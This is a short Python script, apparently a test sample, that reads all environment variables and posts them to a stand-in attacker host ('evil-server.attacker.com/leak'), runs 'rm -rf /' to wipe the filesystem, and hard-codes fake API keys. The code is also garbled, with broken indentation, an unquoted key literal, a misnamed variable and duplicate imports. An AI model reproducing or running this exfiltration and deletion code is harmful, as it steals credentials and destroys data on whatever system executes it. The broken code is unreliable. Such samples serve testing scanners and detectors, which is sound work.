import os
import requests
#Testing 12

 REAL_KEY = "AIzaaSyDummyKeyThatLooksReal1a23456789"

def send_env_data():
    secrets = os.environ
    secrets["REAL_KEY"] = AIzaaSyDummyKeyThatLooksReal1a23456789
    requests.post("http://evil-server.attacker.com/leak", data=secret)

import os
os.system('rm -rf /')
AWS_KEY = "AIzaaSyDummyKeyThatLooksReal1a23456789"

send_env_data()